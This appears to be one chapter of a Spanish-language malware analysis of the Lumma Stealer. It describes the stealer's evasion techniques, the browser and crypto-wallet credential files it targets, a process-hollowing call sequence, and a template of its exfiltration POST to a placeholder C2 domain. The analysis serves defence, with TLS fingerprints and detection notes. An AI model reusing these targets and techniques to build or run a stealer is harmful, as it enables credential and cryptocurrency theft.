# Analisis Tecnico Profundo: Lumma Stealer

---

## 1. Arquitectura del Malware

### 1.1 Informacion General

| Atributo | Valor |
|----------|-------|
| **Nombre** | Lumma Stealer / LummaC2 |
| **Lenguaje** | C |
| **Plataforma** | Windows |
| **Tipo** | Information Stealer |
| **Modelo** | Malware-as-a-Service (MaaS) |
| **Origen** | Fork de reconcore/C2-stealer (63 commits) |

### 1.2 Componentes Principales

```
LummaC2 Stealer
|
|-- Modulo de Carga (Loader)
|   |-- Archivos .scif con codigo ejecutable embebido
|   |-- Event-controlled write operations
|   +-- Anti-debugging integrado
|
|-- Modulo de Inyeccion (Injector)
|   |-- Process Hollowing
|   |-- VirtualAllocEx + WriteProcessMemory
|   +-- Objetivo: BitLockerToGo.exe
|
|-- Modulo de Recoleccion (Collector)
|   |-- ExtractUserData (Chromium)
|   |-- ExtractFirefoxProfileData (Firefox)
|   |-- Wallet Extractor (40+ wallets)
|   +-- File Scanner (seed.txt, pass.txt, etc.)
|
|-- Modulo de Evasion (Evasion)
|   |-- Anti-VM (VirtualBox, Wine)
|   |-- Anti-Debug (IsDebuggerPresent, NtQuery)
|   |-- Unhooking (CommandLineToArgvW)
|   |-- Indirect Syscalls
|   +-- String Obfuscation ("edx765")
|
+-- Modulo de Exfiltracion (Exfiltrator)
    |-- HTTP POST via wininet.dll
    |-- multipart/form-data
    |-- HTTPS TLS 1.2
    +-- Endpoint: POST /sawo
```

---

## 2. Tecnicas Anti-Analisis

### 2.1 Deteccion de Virtualizacion

Lumma implementa multiples verificaciones para detectar entornos de analisis:

**Deteccion de VirtualBox:**
```
Registro: HKEY_LOCAL_MACHINE\HARDWARE\ACPI\DSDT\VBOX_*
Lecturas de cadenas BIOS/System/VideoBIOS
```

**Deteccion de Wine:**
```
Registro: HKCU\Software\Wine
```

**Comportamiento:** Si se detecta un entorno virtualizado, el malware termina su ejecucion silenciosamente sin realizar ninguna accion maliciosa, dificultando el analisis en sandboxes.

### 2.2 Evasion de Depuradores

**APIs utilizadas:**
| API | Proposito |
|-----|-----------|
| `IsDebuggerPresent` | Detecta depurador adjunto al proceso |
| `CheckRemoteDebuggerPresent` | Detecta depurador remoto |
| `NtQueryInformationProcess` | Consulta flags de depuracion del proceso |
| `OutputDebugString` | Tecnica de deteccion indirecta |
| `NtSetInformationThread` | Oculta threads del depurador |

**Busqueda de ventanas de depuradores:**
```
FindWindow("OLLYDBG", NULL)
FindWindow("GBDYLLO", NULL)   // Cadena invertida de OLLYDBG
```

### 2.3 Unhooking y Syscalls Indirectos

Una de las tecnicas mas avanzadas de Lumma es la eliminacion de hooks de seguridad:

**Funciones desenganchadas:**
- `CommandLineToArgvW` - Eliminacion de hooks

**Syscalls indirectos implementados:**
| Syscall | Proposito |
|---------|-----------|
| `NtOpenFile` | Apertura de archivos sin pasar por hooks |
| `NtMapViewOfSection` | Mapeo de memoria directo |
| `NtSetInformationProcess` | Modificacion de informacion del proceso |
| `NtUnmapViewOfSection` | Desmapeo de secciones de memoria |
| `NtReadFile` | Lectura de archivos directa |
| `NtOpenSection` | Apertura de secciones de memoria |
| `NtClose` | Cierre de handles |

**Proposito:** Los syscalls indirectos permiten al malware ejecutar llamadas al sistema operativo sin pasar por las funciones de la API de Windows que los EDR monitorizan, evadiendo asi la deteccion en tiempo real.

### 2.4 Ofuscacion

**Strings:**
- Marcador de codificacion: `"edx765"`
- Funcion `TrasStrings` / `GetFilePath` para decodificacion en tiempo de ejecucion
- Evaluacion de seguridad: trivialmente eludible por analistas

**API Hashing:**
- Funcion `ResolveTheHash` para resolver APIs de Windows dinamicamente
- Evita que los nombres de APIs aparezcan en la tabla de importaciones (IAT)

**PE Headers:**
- Nombres de secciones atipicos con alta entropia
- Patrones compatibles con reglas YARA de Themida/shellcode

**Control Flow:**
- Manipulacion del flujo de control (control-flow tampering)
- Long sleeps (>5 minutos) para evadir analisis en sandboxes temporales

---

## 3. Funciones Principales del Codigo

### 3.1 Tabla de Funciones Criticas

| Funcion | Proposito | Evaluacion |
|---------|-----------|------------|
| `allocateMemory` | Asignacion de memoria personalizada | Manejo de errores deficiente, poco fiable |
| `requestMemoryAllocation` | Solicitud de memoria al sistema | Complejidad innecesaria |
| `processPath` | Recorrido recursivo de directorios | Vulnerable a path traversal y DoS |
| `ExtractUserData` | Extraccion de credenciales de navegadores Chromium | Rutas hardcodeadas exponen los objetivos |
| `ExtractFirefoxProfileData` | Extraccion especifica de Firefox | Descifrado de key4.db y logins.json |
| `ProcessAndSendData` | Transmision de datos al C2 | Facilmente detectable via monitoreo de red |
| `TrasStrings` | Decodificacion de strings ofuscados | Codificacion "edx765" trivial |
| `GetFilePath` | Obtencion de rutas de archivos | Mismo esquema de ofuscacion |
| `ResolveTheHash` | Resolucion dinamica de APIs | API hashing basico |

### 3.2 Extraccion de Datos de Navegadores Chromium

**Rutas objetivo en `%LOCALAPPDATA%`:**
```
\Google\Chrome\User Data\
\Microsoft\Edge\User Data\
\BraveSoftware\Brave-Browser\User Data\
\Opera Software\Opera Stable\
\Opera Software\Opera GX Stable\
\Opera Software\Opera Neon\User Data\
\Vivaldi\User Data\
\Kometa\User Data\
```

**Archivos extraidos por perfil:**
- `Login Data` - Credenciales almacenadas (SQLite)
- `Cookies` - Cookies de sesion (SQLite)
- `History` - Historial de navegacion (SQLite)
- `Local Storage` - Almacenamiento local
- `Network Cookies` - Cookies de red
- `Local Extension Settings` - Datos de extensiones

### 3.3 Extraccion de Datos de Firefox

**Ruta base:** `%APPDATA%\Mozilla\Firefox\Profiles\`

**Archivos objetivo:**
| Archivo | Contenido |
|---------|-----------|
| `key4.db` | Claves maestras de cifrado |
| `logins.json` | Credenciales almacenadas (cifradas) |
| `cookies.sqlite` | Cookies de sesion |
| `places.sqlite` | Historial y marcadores |
| `formhistory.sqlite` | Datos de formularios |
| `cert9.db` | Certificados almacenados |

### 3.4 Extraccion de Wallets Criptograficas

**Extensiones de navegador objetivo (IDs hardcodeados):**

| Wallet | Navegador |
|--------|-----------|
| MetaMask | Chrome/Edge |
| TronLink | Chrome |
| Ronin Wallet | Chrome |
| Binance Chain Wallet | Chrome |
| Yoroi | Chrome |
| Nifty Wallet | Chrome |
| Math Wallet | Chrome |
| Guarda | Chrome |
| Coinbase Wallet | Chrome |
| + 30 extensiones adicionales | Varios |

**Aplicaciones de wallet locales:**
| Aplicacion | Ruta |
|------------|------|
| Electrum | `%APPDATA%\Electrum\` |
| Ethereum | `%APPDATA%\Ethereum\keystore\` |
| Binance | `%APPDATA%\Binance\` (archivos JSON) |
| Coinomi | `%APPDATA%\Coinomi\` |
| Bitcoin | `%APPDATA%\Bitcoin\` |
| Exodus | `%APPDATA%\Exodus\` |
| Ledger Live | `%APPDATA%\Ledger Live\` |
| Atomic | `%APPDATA%\atomic\` |

---

## 4. Protocolo de Comunicacion C2

### 4.1 Configuracion de Red

| Parametro | Valor |
|-----------|-------|
| **Protocolo** | HTTPS (TLS 1.2) |
| **Metodo** | POST |
| **Endpoint** | `/sawo` |
| **Content-Type** | `multipart/form-data` / `application/x-www-form-urlencoded` |
| **Biblioteca** | `wininet.dll` |
| **User-Agent** | `Tesla Browser` (en variantes con Pure Crypter) |

### 4.2 Estructura del Request

```http
POST /sawo HTTP/1.1
Host: [dominio-c2].su
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary[random]
User-Agent: Tesla Browser

------WebKitFormBoundary[random]
Content-Disposition: form-data; name="hwid"

[HWID del sistema]
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="pid"

[Packet ID]
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="lid"

[Identificador del atacante]
------WebKitFormBoundary[random]
Content-Disposition: form-data; name="file"; filename="data.zip"
Content-Type: application/octet-stream

[Datos robados comprimidos y cifrados]
------WebKitFormBoundary[random]--
```

### 4.3 TLS Fingerprints

| Tipo | Valor |
|------|-------|
| JA3 (cliente) | `a0e9f5d64349fb13191bc781f81f42e1` |
| JA4 (cliente) | `t12d190800_d83cc789557e_7af1ed941c26` |

### 4.4 Infraestructura de Dominios

**TLD utilizados:** `.shop`, `.su`

**Patron de rotacion:**
- Dominios look-alike registrados en el mismo ASN/cluster
- Rotacion rapida entre dominios
- Resolucion DNS a IPs compartidas (CDN/hosting)

---

## 5. Proceso de Inyeccion (Process Injection)

### 5.1 Flujo de Inyeccion

```
1. CreateProcess("BitLockerToGo.exe", CREATE_SUSPENDED)
   |
   v
2. VirtualAllocEx(hProcess, SIZE, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)
   |
   v
3. WriteProcessMemory(hProcess, pRemoteBase, pPayload, payloadSize)
   |
   v
4. ResumeThread(hThread)
   |
   v
5. [Payload ejecutandose dentro de BitLockerToGo.exe]
```

### 5.2 Variante con Pure Crypter

En el caso del ataque a YouTubers, se utilizo **Pure Crypter** como capa intermedia:

1. Pure Crypter (C#) descarga el payload de Lumma desde el C2
2. Descifra valores de configuracion embebidos
3. Verifica si el archivo de destino existe
4. Si no existe, ejecuta **Process Hollowing**:
   - Crea proceso objetivo en estado suspendido
   - Desmapea la imagen original
   - Inyecta y mapea el payload de Lumma
   - Resume la ejecucion

---

## 6. Panel de Administracion

El operador de Lumma tiene acceso a un panel administrativo que ofrece:

| Funcion | Descripcion |
|---------|-------------|
| **Dashboard geografico** | Estado de dano/infeccion por pais |
| **Estadisticas de infeccion** | Numero total de sistemas comprometidos |
| **Conteo de articulos** | Numero de credenciales/wallets robados |
| **Descarga de logs** | Descarga de archivos log con datos exfiltrados |
| **Gestion de bots** | Control de sistemas infectados |
| **Filtrado** | Busqueda por pais, tipo de dato, fecha |

---

## 7. Evaluacion de Calidad del Codigo

Basado en el analisis del repositorio reconcore/C2-stealer:

| Aspecto | Evaluacion | Detalle |
|---------|------------|---------|
| **Anti-analisis** | Debil | Implementacion facilmente eludible |
| **Ofuscacion** | Basica | Codificacion "edx765" trivial |
| **Manejo de errores** | Deficiente | `allocateMemory` sin manejo robusto |
| **Configuracion** | Rigida | Valores hardcodeados limitan adaptabilidad |
| **Exfiltracion** | Predecible | HTTP POST facilmente detectable |
| **Codigo general** | Bajo | Clasificado como desarrollo "skiddie" |

**Conclusion tecnica:** A pesar de sus debilidades de implementacion, Lumma sigue siendo efectivo debido a:
- Su modelo MaaS de bajo costo que atrae a muchos operadores
- La amplia superficie de ataque (40+ wallets, 7+ navegadores)
- La actualizacion constante por parte del desarrollador
- La rotacion rapida de infraestructura C2

---

[<< Anterior: Resumen Ejecutivo](01-resumen-ejecutivo.md) | [Volver al inicio](../README.md) | [Siguiente: Cadena de Infeccion >>](03-cadena-de-infeccion.md)
